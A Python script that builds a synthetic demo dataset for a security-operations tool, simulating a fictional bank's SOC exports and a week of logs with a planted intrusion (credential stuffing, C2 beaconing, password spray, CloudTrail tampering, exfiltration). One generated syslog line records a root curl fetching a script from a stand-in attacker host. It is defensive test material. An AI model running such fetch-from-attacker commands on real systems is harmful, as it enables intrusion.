"""Writes the demo dataset pack (demo/datasets/) for presentations.

The organisation is fictional: "Indus Ledger Bank", a mid-size cooperative bank. Every file is generated; nothing
comes from a real organisation. External attacker addresses use the documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24), which never belong to anyone on the internet.

    python -m app.scripts.make_demo_pack

1-submissions  the bank's November 2026 SOC exports, each written the way a different real tool exports it
               (tab-separated asset register, Sentinel-style alerts in JSON lines, ServiceNow-style cases in CSV,
               SOAR case history in JSON, collector health in Parquet)
2-log-lens     raw logs from the last week of November, in nine formats, with one incident planted across them
3-refused      files the upload must refuse, to show the safety checks
"""

from __future__ import annotations

import csv
import io
import json
import random
import uuid
import zipfile
from datetime import UTC, date, datetime, timedelta
from pathlib import Path

import duckdb

from app.seed.simulator import Simulator

ROOT = Path(__file__).resolve().parents[3] / "demo" / "datasets"
IST = timedelta(hours=5, minutes=30)
START = datetime(2026, 11, 24, tzinfo=UTC) - IST  # 24 Nov 00:00 IST
DAYS = 7
ATTACKER = "203.0.113.45"
ATTACKER2 = "198.51.100.23"
SCANNER = "192.0.2.77"
C2 = "198.51.100.200"
BEACON_HOST = "10.20.5.31"
SILENCE = (datetime(2026, 11, 27, 1, 40, tzinfo=UTC) - IST, datetime(2026, 11, 27, 4, 55, tzinfo=UTC) - IST)
STUFFING = (datetime(2026, 11, 28, 22, 10, tzinfo=UTC) - IST, datetime(2026, 11, 28, 22, 40, tzinfo=UTC) - IST)
STAFF = ["a.rao", "b.menon", "c.iyer", "d.shah", "e.khan", "f.das", "g.nair", "h.joshi", "i.pillai", "j.verma", "k.reddy",
         "l.gupta", "m.bose", "n.patel", "o.singh", "p.kulkarni"]
NAMES = ["Asha Rao", "Bhavesh Menon", "Chitra Iyer", "Deepak Shah", "Farah Khan", "Gopal Das", "Harini Nair", "Imran Joshi"]


def daily_weight(ts: datetime) -> float:
    """Busier in Indian business hours, quiet at night, lighter on Sunday."""
    local = ts + IST
    h = local.hour + local.minute / 60
    base = 0.15 + 0.85 * max(0.0, 1 - abs(h - 14) / 8) ** 1.5
    return base * (0.5 if local.weekday() == 6 else 1.0)


def timeline(rng: random.Random, per_hour: float, *, silence: bool = False) -> list[datetime]:
    out = []
    t = START
    end = START + timedelta(days=DAYS)
    while t < end:
        n = int(rng.gauss(per_hour * daily_weight(t), per_hour * 0.08 + 1))
        for _ in range(max(round(per_hour * 0.1), n)):  # a busy system is never completely quiet for an hour
            ts = t + timedelta(seconds=rng.uniform(0, 3600))
            if silence and SILENCE[0] <= ts < SILENCE[1]:
                continue
            out.append(ts)
        t += timedelta(hours=1)
    return sorted(out)


def inside(ts: datetime, window: tuple[datetime, datetime]) -> bool:
    return window[0] <= ts < window[1]


def spread(rng: random.Random, window: tuple[datetime, datetime], n: int) -> list[datetime]:
    span = (window[1] - window[0]).total_seconds()
    return sorted(window[0] + timedelta(seconds=rng.uniform(0, span)) for _ in range(n))


# ------------------------------------------------------------------------------------------------ 1-submissions

def submissions(out: Path) -> None:
    out.mkdir(parents=True, exist_ok=True)
    rng = random.Random(2026)
    # Two months are simulated and only November is written: the weak profile makes one complete earlier month's
    # case history go missing, and that should be October, not the month the demo uses.
    sim = Simulator(uuid.UUID(int=21), uuid.UUID(int=22), prefix="ILB", size_band="medium", profile="weak", seed=2026,
                    end=date(2026, 11, 30), days=61)
    rows = sim.run().rows
    sim.strip_private_keys()

    def nov(value: datetime | date) -> bool:
        d = value.date() if isinstance(value, datetime) else value
        return (d.year, d.month) == (2026, 11)

    rows["alerts"] = [a for a in rows["alerts"] if nov(a["detected_at"])]
    rows["cases"] = [c for c in rows["cases"] if nov(c["opened_at"])]
    case_ids = {c["id"] for c in rows["cases"]}
    rows["alerts"] = [a for a in rows["alerts"] if a["case_id"] is None or a["case_id"] in case_ids]
    rows["case_events"] = [e for e in rows["case_events"] if e["case_id"] in case_ids]
    rows["log_source_days"] = [d for d in rows["log_source_days"] if nov(d["day"])]
    assets = {a["id"]: a for a in rows["assets"]}
    analysts = {a["id"]: NAMES[i % len(NAMES)] for i, a in enumerate(rows["analysts"])}
    cases = {c["id"]: c for c in rows["cases"]}
    sev_word = {1: "Informational", 2: "Low", 3: "Medium", 4: "High"}

    expected: dict = {}
    for ce in rows["coverage_expectations"]:
        expected.setdefault(ce["asset_id"], []).append(ce["source_type"])
    tier = {4: "Tier 1", 3: "Tier 2", 2: "Tier 3", 1: "Tier 4"}
    with (out / "asset_register.tsv").open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f, delimiter="\t")
        w.writerow(["Asset Name", "Asset Class", "Crown Jewel Tier", "Lifecycle", "Support Group", "Monitoring", "Retired On"])
        for a in rows["assets"]:
            w.writerow([a["name"], a["asset_type"].replace("_", " ").title(), tier[a["criticality"]],
                        "Retired" if a["status"] == "decommissioned" else "Operational", a["owner_team"],
                        "; ".join(expected.get(a["id"], [])), a["decommissioned_on"].strftime("%d-%m-%Y") if a["decommissioned_on"] else ""])

    with (out / "sentinel_alerts.jsonl").open("w", encoding="utf-8") as f:
        for a in rows["alerts"]:
            case = cases.get(a["case_id"])
            f.write(json.dumps({
                "SystemAlertId": a["external_id"], "TimeGenerated": a["detected_at"].strftime("%Y-%m-%dT%H:%M:%S.000Z"),
                "AlertName": a["rule_name"], "AlertSeverity": sev_word[a["severity"]], "ProviderName": a["detector"],
                "Tactics": a["tactic"], "Techniques": a["technique"], "CompromisedEntity": assets[a["asset_id"]]["name"],
                "IncidentNumber": case["external_id"] if case else None}) + "\n")

    state = {"closed": "Closed", "open": "In Progress", "triage": "In Progress", "escalated": "On Hold"}
    close = {"true_positive": "Solved (Permanently)", "benign_positive": "Closed/Resolved by Caller",
             "false_positive": "Not Solved (Not Reproducible)"}
    with (out / "servicenow_incidents.csv").open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["number", "short_description", "priority", "opened_at", "state", "close_code", "assigned_to", "cmdb_ci",
                    "closed_at", "close_notes"])
        for c in rows["cases"]:
            w.writerow([c["external_id"], c["title"], f"{5 - c['severity']} - {['', 'Planning', 'Moderate', 'High', 'Critical'][c['severity']]}",
                        c["opened_at"].strftime("%d-%m-%Y %H:%M:%S"), state.get(c["status"], "In Progress"),
                        close.get(c["disposition"] or "", ""), analysts.get(c["assigned_analyst_id"], ""),
                        assets[c["asset_id"]]["name"] if c["asset_id"] else "",
                        c["closed_at"].strftime("%d-%m-%Y %H:%M:%S") if c["closed_at"] else "", c["closure_note"] or ""])

    verbs = {"created": "Created", "assigned": "Assigned", "triage_started": "Investigation started", "escalated": "Escalated",
             "note": "Note added", "contained": "Contained", "closed": "Closed"}
    events = [{"incident_number": cases[e["case_id"]]["external_id"], "timestamp": e["occurred_at"].strftime("%Y-%m-%d %H:%M:%S"),
               "event_type": verbs.get(e["action"], e["action"]), "changed_by": analysts.get(e["analyst_id"], ""),
               "comment": e["detail"] or ""} for e in rows["case_events"]]
    (out / "soar_case_history.json").write_text(json.dumps(events, indent=1), encoding="utf-8")

    sources = {s["id"]: s for s in rows["log_sources"]}
    tmp = out / "_health.csv"
    with tmp.open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["collector", "report_date", "volume", "log_type", "host"])
        for d in rows["log_source_days"]:
            s = sources[d["log_source_id"]]
            w.writerow([s["name"], d["day"].isoformat(), d["event_count"], s["source_type"], assets[s["asset_id"]]["name"]])
    con = duckdb.connect()
    con.execute(f"COPY (SELECT * FROM read_csv('{tmp.as_posix()}', header=true)) TO '{(out / 'collector_health.parquet').as_posix()}' (FORMAT parquet)")
    con.close()
    tmp.unlink()
    del rng


# ------------------------------------------------------------------------------------------------ 2-log-lens

PATHS = [("/", 30), ("/netbanking/login", 18), ("/netbanking/dashboard", 14), ("/netbanking/statements", 8),
         ("/netbanking/transfer", 6), ("/static/app.js", 25), ("/static/style.css", 25), ("/api/v2/balance", 12),
         ("/api/v2/beneficiaries", 5), ("/contact", 3), ("/branches", 4)]
AGENTS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
          "Mozilla/5.0 (Linux; Android 15) AppleWebKit/537.36 Chrome/131.0 Mobile Safari/537.36",
          "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Version/18.1 Mobile Safari/604.1",
          "IndusLedgerApp/4.2 (Android)"]


def apache_time(ts: datetime) -> str:
    return (ts + IST).strftime("%d/%b/%Y:%H:%M:%S +0530")


def web_access(out: Path, rng: random.Random) -> None:
    lines = []
    clients = [f"49.{rng.randint(32, 47)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}" for _ in range(900)]
    for ts in timeline(rng, 260, silence=True):
        path = rng.choices([p for p, _ in PATHS], weights=[w for _, w in PATHS])[0]
        method = "POST" if path in ("/netbanking/login", "/netbanking/transfer") and rng.random() < 0.7 else "GET"
        status = rng.choices([200, 304, 302, 404, 500], weights=[80, 10, 6, 3, 1])[0]
        if path == "/netbanking/login" and method == "POST":
            status = rng.choices([302, 401], weights=[92, 8])[0]
        size = 0 if status in (304, 302) else rng.randint(400, 48000)
        lines.append((ts, f'{rng.choice(clients)} - - [{apache_time(ts)}] "{method} {path} HTTP/1.1" {status} {size} '
                          f'"https://www.indusledger.example/" "{rng.choice(AGENTS)}"'))
    for ts in spread(rng, STUFFING, 1860):
        ip = ATTACKER if rng.random() < 0.7 else ATTACKER2
        status = 401 if rng.random() > 0.004 else 302
        lines.append((ts, f'{ip} - - [{apache_time(ts)}] "POST /netbanking/login HTTP/1.1" {status} 512 "-" "python-requests/2.32.3"'))
    scan = (datetime(2026, 11, 25, 9, 2, tzinfo=UTC), datetime(2026, 11, 25, 9, 9, tzinfo=UTC))
    probes = ["/wp-admin/", "/.env", "/phpmyadmin/", "/.git/config", "/admin.php", "/server-status", "/backup.zip", "/config.json"]
    for ts in spread(rng, scan, 420):
        lines.append((ts, f'{SCANNER} - - [{apache_time(ts)}] "GET {rng.choice(probes)} HTTP/1.1" 404 196 "-" "Mozilla/5.0 zgrab/0.x"'))
    lines.sort()
    (out / "web_access.log").write_text("\n".join(t for _, t in lines) + "\n", encoding="utf-8")


def auth_syslog(out: Path, rng: random.Random) -> None:
    lines = []
    for ts in timeline(rng, 22):
        user = rng.choice(STAFF[:6])
        pid = rng.randint(1000, 65000)
        kind = rng.random()
        if kind < 0.6:
            msg, pri = f"Accepted publickey for {user} from 10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)} port {rng.randint(40000, 65000)} ssh2", 86
            app = f"sshd[{pid}]"
        elif kind < 0.85:
            msg, pri, app = f"pam_unix(sshd:session): session closed for user {user}", 86, f"sshd[{pid}]"
        else:
            msg, pri, app = f"{user} : TTY=pts/{rng.randint(0, 4)} ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/systemctl status nginx", 85, "sudo"
        lines.append((ts, pri, app, msg))
    burst = (STUFFING[0] - timedelta(minutes=55), STUFFING[0] - timedelta(minutes=5))
    for ts in spread(rng, burst, 640):
        user = rng.choice(["root", "admin", "oracle", "ubuntu", "test", "postgres", "backup", "deploy"])
        lines.append((ts, 84, f"sshd[{rng.randint(1000, 65000)}]", f"Failed password for invalid user {user} from {ATTACKER} port {rng.randint(30000, 65000)} ssh2"))
    lines.append((burst[1] + timedelta(minutes=2), 86, "sshd[51342]", f"Accepted password for deploy from {ATTACKER} port 51022 ssh2"))
    lines.append((burst[1] + timedelta(minutes=3), 85, "sudo", "deploy : TTY=pts/3 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -s http://198.51.100.200/x.sh"))
    lines.sort()
    # BSD syslog pads one-digit days with a space ("Nov  4"); every day in this week has two digits.
    text = "\n".join(f"<{pri}>{(ts + IST).strftime('%b %d %H:%M:%S')} ilb-jump-01 {app}: {msg}" for ts, pri, app, msg in lines)
    (out / "linux_auth_syslog.log").write_text(text + "\n", encoding="utf-8")


def firewall_cef(out: Path, rng: random.Random) -> None:
    lines = []
    def cef(ts, sig, name, sev, src, dst, spt, dpt, proto, act, extra=""):
        ms = int(ts.timestamp() * 1000)
        return (ts, f"CEF:0|Perimeta|NGFW 7|7.2.1|{sig}|{name}|{sev}|rt={ms} src={src} dst={dst} spt={spt} dpt={dpt} proto={proto} "
                    f"act={act} deviceInboundInterface=port{rng.randint(1, 4)}{extra}")
    for ts in timeline(rng, 70):
        if rng.random() < 0.8:
            lines.append(cef(ts, 1000, "Traffic allowed", 2, f"10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)}",
                             f"{rng.randint(13, 200)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}",
                             rng.randint(40000, 65000), rng.choice([443, 443, 443, 80, 53, 123]), "TCP", "allowed"))
        else:
            lines.append(cef(ts, 1001, "Traffic denied", 4, f"{rng.randint(13, 200)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}",
                             "10.10.1.10", rng.randint(1024, 65000), rng.choice([22, 3389, 445, 23, 1433]), "TCP", "blocked"))
    t = datetime(2026, 11, 26, 6, 0, tzinfo=UTC)
    while t < START + timedelta(days=DAYS):
        lines.append(cef(t + timedelta(seconds=rng.uniform(-8, 8)), 1000, "Traffic allowed", 2, BEACON_HOST, C2,
                         rng.randint(40000, 65000), 4444, "TCP", "allowed", " cs1Label=app cs1=unknown-tcp"))
        t += timedelta(minutes=5)
    for ts in spread(rng, STUFFING, 300):
        lines.append(cef(ts, 2100, "Brute force threshold exceeded", 8, ATTACKER, "10.10.1.20", rng.randint(30000, 65000), 443,
                         "TCP", "blocked"))
    lines.sort()
    (out / "firewall_cef.log").write_text("\n".join(t for _, t in lines) + "\n", encoding="utf-8")


def zeek_conn(out: Path, rng: random.Random) -> None:
    head = ["#separator \\x09", "#set_separator\t,", "#empty_field\t(empty)", "#unset_field\t-", "#path\tconn",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state",
            "#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\tinterval\tcount\tcount\tstring"]
    rows = []
    def uid():
        return "C" + "".join(rng.choice("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz0123456789") for _ in range(17))
    for ts in timeline(rng, 55):
        svc, port = rng.choice([("ssl", 443), ("ssl", 443), ("dns", 53), ("http", 80), ("-", 8443)])
        rows.append((ts, f"10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)}", rng.randint(40000, 65000),
                     f"{rng.randint(13, 200)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}", port,
                     "udp" if svc == "dns" else "tcp", svc, round(rng.expovariate(1 / 4), 3), rng.randint(200, 90000),
                     rng.randint(200, 900000), rng.choice(["SF", "SF", "SF", "S0", "REJ"])))
    t = datetime(2026, 11, 26, 6, 0, tzinfo=UTC)
    while t < START + timedelta(days=DAYS):
        rows.append((t + timedelta(seconds=rng.uniform(-8, 8)), BEACON_HOST, rng.randint(40000, 65000), C2, 4444, "tcp", "-",
                     round(rng.uniform(0.2, 0.6), 3), rng.randint(300, 420), rng.randint(90, 140), "SF"))
        t += timedelta(minutes=5)
    rows.append((datetime(2026, 11, 29, 21, 14, tzinfo=UTC), BEACON_HOST, 51515, C2, 4444, "tcp", "-", 1843.2, 503316480, 4096, "SF"))
    rows.sort()
    body = ["\t".join([f"{ts.timestamp():.6f}", uid(), o, str(op), r, str(rp), pr, s, str(d), str(ob), str(rb), st])
            for ts, o, op, r, rp, pr, s, d, ob, rb, st in rows]
    (out / "zeek_conn.log").write_text("\n".join(head + body + ["#close\t2026-12-01-00-00-00"]) + "\n", encoding="utf-8")


def windows_events(out: Path, rng: random.Random) -> None:
    hosts = ["ILB-DC-01", "ILB-DC-02", "ILB-FS-01", "ILB-CBS-APP-01"]
    events = []
    def ev(ts, code, action, outcome, host, user, ip, logon_type=None, extra=None):
        record = {"@timestamp": ts.strftime("%Y-%m-%dT%H:%M:%S.%fZ")[:-4] + "Z",
                  "event": {"code": code, "action": action, "outcome": outcome, "provider": "Microsoft-Windows-Security-Auditing"},
                  "host": {"name": host}, "user": {"name": user, "domain": "INDUSLEDGER"},
                  "source": {"ip": ip} if ip else {}, "winlog": {"channel": "Security", "event_data": {"TargetUserName": user}}}
        if logon_type:
            record["winlog"]["event_data"]["LogonType"] = logon_type
        if extra:
            record["winlog"]["event_data"].update(extra)
        events.append((ts, record))
    for ts in timeline(rng, 45):
        user = rng.choice(STAFF)
        r = rng.random()
        if r < 0.75:
            ev(ts, 4624, "logged-in", "success", rng.choice(hosts), user, f"10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)}", rng.choice([2, 3, 10]))
        elif r < 0.93:
            ev(ts, 4634, "logged-out", "success", rng.choice(hosts), user, None)
        else:
            ev(ts, 4625, "logon-failed", "failure", rng.choice(hosts), user, f"10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)}", 3,
               {"Status": "0xC000006D", "SubStatus": "0xC000006A"})
    spray = (datetime(2026, 11, 29, 20, 30, tzinfo=UTC), datetime(2026, 11, 29, 21, 5, tzinfo=UTC))
    for ts in spread(rng, spray, 480):
        ev(ts, 4625, "logon-failed", "failure", "ILB-DC-01", rng.choice(STAFF + ["svc_backup", "svc_sql", "administrator"]),
           BEACON_HOST, 3, {"Status": "0xC000006D", "SubStatus": "0xC000006A"})
    t = spray[1] + timedelta(minutes=1)
    ev(t, 4624, "logged-in", "success", "ILB-DC-01", "svc_backup", BEACON_HOST, 3)
    ev(t + timedelta(seconds=2), 4672, "special-privileges-assigned", "success", "ILB-DC-01", "svc_backup", BEACON_HOST)
    ev(t + timedelta(minutes=4), 4720, "added-user-account", "success", "ILB-DC-01", "svc_backup", BEACON_HOST, None,
       {"TargetUserName": "helpdesk_tmp", "SubjectUserName": "svc_backup"})
    ev(t + timedelta(minutes=5), 4732, "added-member-to-group", "success", "ILB-DC-01", "svc_backup", BEACON_HOST, None,
       {"TargetUserName": "Administrators", "MemberName": "helpdesk_tmp"})
    events.sort(key=lambda e: e[0])
    with (out / "windows_security_events.jsonl").open("w", encoding="utf-8") as f:
        for _, r in events:
            f.write(json.dumps(r) + "\n")


def cloudtrail(out: Path, rng: random.Random) -> None:
    records = []
    names = [("ec2.amazonaws.com", "DescribeInstances"), ("s3.amazonaws.com", "GetObject"), ("s3.amazonaws.com", "PutObject"),
             ("iam.amazonaws.com", "ListUsers"), ("sts.amazonaws.com", "AssumeRole"), ("kms.amazonaws.com", "Decrypt"),
             ("rds.amazonaws.com", "DescribeDBInstances"), ("cloudwatch.amazonaws.com", "GetMetricData")]
    def rec(ts, source, name, user, ip, error=None, extra=None):
        r = {"eventVersion": "1.10", "eventTime": ts.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventSource": source, "eventName": name,
             "awsRegion": "ap-south-1", "sourceIPAddress": ip, "userAgent": "aws-cli/2.22 Python/3.12",
             "userIdentity": {"type": "IAMUser", "userName": user, "arn": f"arn:aws:iam::111122223333:user/{user}"},
             "eventID": str(uuid.UUID(int=rng.getrandbits(128))), "readOnly": name.startswith(("Describe", "Get", "List"))}
        if error:
            r["errorCode"] = error
        if extra:
            r.update(extra)
        records.append((ts, r))
    for ts in timeline(rng, 9):
        s, n = rng.choice(names)
        rec(ts, s, n, rng.choice(["ci-deployer", "a.rao", "d.shah", "backup-job"]), f"13.{rng.randint(200, 235)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}")
    t = datetime(2026, 11, 29, 21, 30, tzinfo=UTC)
    for i in range(6):
        rec(t + timedelta(seconds=20 * i), "signin.amazonaws.com", "ConsoleLogin", "d.shah", ATTACKER, "Failed authentication",
            {"responseElements": {"ConsoleLogin": "Failure"}, "additionalEventData": {"MFAUsed": "No"}})
    rec(t + timedelta(minutes=3), "signin.amazonaws.com", "ConsoleLogin", "d.shah", ATTACKER, None,
        {"responseElements": {"ConsoleLogin": "Success"}, "additionalEventData": {"MFAUsed": "No"}})
    rec(t + timedelta(minutes=9), "cloudtrail.amazonaws.com", "StopLogging", "d.shah", ATTACKER)
    rec(t + timedelta(minutes=11), "s3.amazonaws.com", "PutBucketPolicy", "d.shah", ATTACKER, None,
        {"requestParameters": {"bucketName": "ilb-statements-archive", "policy": "Principal:*"}})
    records.sort(key=lambda r: r[0])
    (out / "cloudtrail.json").write_text(json.dumps({"Records": [r for _, r in records]}, indent=1), encoding="utf-8")


def app_log(out: Path, rng: random.Random) -> None:
    lines = []
    for ts in timeline(rng, 30):
        level = rng.choices(["INFO", "INFO", "INFO", "DEBUG", "WARN", "ERROR"], weights=[50, 20, 10, 10, 7, 3])[0]
        msg = rng.choice(["Payment authorised ref=PAY{0}", "Statement generated for account ****{1}", "Session refreshed for customer",
                          "Beneficiary added pending cooling period", "Downstream core banking call took {2} ms",
                          "Retrying ledger post (attempt 2)"]).format(rng.randint(100000, 999999), rng.randint(1000, 9999), rng.randint(40, 900))
        lines.append((ts, level, msg))
    outage = (datetime(2026, 11, 28, 11, 5, tzinfo=UTC), datetime(2026, 11, 28, 11, 32, tzinfo=UTC))
    for ts in spread(rng, outage, 380):
        lines.append((ts, "ERROR", "Core banking connection pool exhausted (timeout 30000 ms)"))
    lines.sort()
    text = "\n".join(f"{(ts + IST).strftime('%Y-%m-%d %H:%M:%S')},{ts.microsecond // 1000:03d} {lv} [payments-api] {m}" for ts, lv, m in lines)
    (out / "payments_app.log").write_text(text + "\n", encoding="utf-8")


def proxy_logfmt(out: Path, rng: random.Random) -> None:
    sites = [("portal.office.example", "business"), ("mail.indusledger.example", "business"), ("news.example", "news"),
             ("cdn.example", "infrastructure"), ("video.example", "streaming"), ("files.example", "file-sharing")]
    lines = []
    for ts in timeline(rng, 50):
        host, cat = rng.choice(sites)
        action = "blocked" if cat == "streaming" and rng.random() < 0.6 else "allowed"
        lines.append((ts, f'time={ts.strftime("%Y-%m-%dT%H:%M:%SZ")} client=10.20.{rng.randint(1, 9)}.{rng.randint(2, 250)} '
                          f'user={rng.choice(STAFF)} method={rng.choice(["GET", "GET", "GET", "POST"])} host={host} status=200 '
                          f'bytes_out={rng.randint(300, 9000)} bytes_in={rng.randint(1000, 400000)} category={cat} action={action}'))
    exfil = (datetime(2026, 11, 30, 4, 0, tzinfo=UTC), datetime(2026, 11, 30, 5, 30, tzinfo=UTC))
    for ts in spread(rng, exfil, 60):
        lines.append((ts, f'time={ts.strftime("%Y-%m-%dT%H:%M:%SZ")} client=10.20.4.18 user=h.joshi method=POST host=files.example '
                          f'status=200 bytes_out={rng.randint(40_000_000, 90_000_000)} bytes_in=1200 category=file-sharing action=allowed'))
    lines.sort()
    (out / "web_proxy_logfmt.log").write_text("\n".join(t for _, t in lines) + "\n", encoding="utf-8")


def vpn_parquet(out: Path, rng: random.Random) -> None:
    tmp = out / "_vpn.csv"
    with tmp.open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["session_start", "session_end", "user", "client_ip", "country", "mfa", "bytes_in", "bytes_out"])
        for ts in timeline(rng, 6):
            dur = timedelta(minutes=rng.randint(10, 300))
            w.writerow([ts.strftime("%Y-%m-%d %H:%M:%S"), (ts + dur).strftime("%Y-%m-%d %H:%M:%S"), rng.choice(STAFF),
                        f"49.{rng.randint(32, 47)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}", "IN", "yes",
                        rng.randint(10**6, 4 * 10**8), rng.randint(10**5, 5 * 10**7)])
        t = datetime(2026, 11, 29, 21, 25, tzinfo=UTC)
        w.writerow([t.strftime("%Y-%m-%d %H:%M:%S"), (t + timedelta(hours=2)).strftime("%Y-%m-%d %H:%M:%S"), "d.shah", ATTACKER,
                    "NL", "no", 3 * 10**9, 2 * 10**6])
    con = duckdb.connect()
    con.execute(f"COPY (SELECT * FROM read_csv('{tmp.as_posix()}', header=true)) TO '{(out / 'vpn_sessions.parquet').as_posix()}' (FORMAT parquet)")
    con.close()
    tmp.unlink()


# ------------------------------------------------------------------------------------------------ 3-refused

def refused(out: Path) -> None:
    out.mkdir(parents=True, exist_ok=True)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:  # the minimum shape of an .xlsx workbook: a ZIP with Office parts
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("xl/workbook.xml", '<?xml version="1.0"?><workbook/>')
    (out / "quarterly_risk_register.xlsx").write_bytes(buf.getvalue())
    (out / "scan_results.csv").write_bytes(b"%PDF-1.7\n% This is a PDF renamed to .csv. CyberSPECTRA reads the content, not the name.\n%%EOF\n")
    (out / "windows_events.xml").write_text('<?xml version="1.0"?>\n<Events><Event><System><EventID>4625</EventID></System></Event></Events>\n',
                                            encoding="utf-8")
    (out / "meeting_notes.txt").write_text("Notes from the SOC review on 2 December.\nAction: check why the web server log went quiet on 27 November.\n",
                                           encoding="utf-8")


def main() -> None:
    rng = random.Random(1126)
    submissions(ROOT / "1-submissions")
    lens = ROOT / "2-log-lens"
    lens.mkdir(parents=True, exist_ok=True)
    for fn in (web_access, auth_syslog, firewall_cef, zeek_conn, windows_events, cloudtrail, app_log, proxy_logfmt, vpn_parquet):
        fn(lens, rng)
    refused(ROOT / "3-refused")
    print(f"Wrote the demo pack to {ROOT}:")
    for p in sorted(ROOT.rglob("*")):
        if p.is_file():
            print(f"  {p.relative_to(ROOT).as_posix():<46} {p.stat().st_size / 1024:9.1f} KB")


if __name__ == "__main__":
    main()
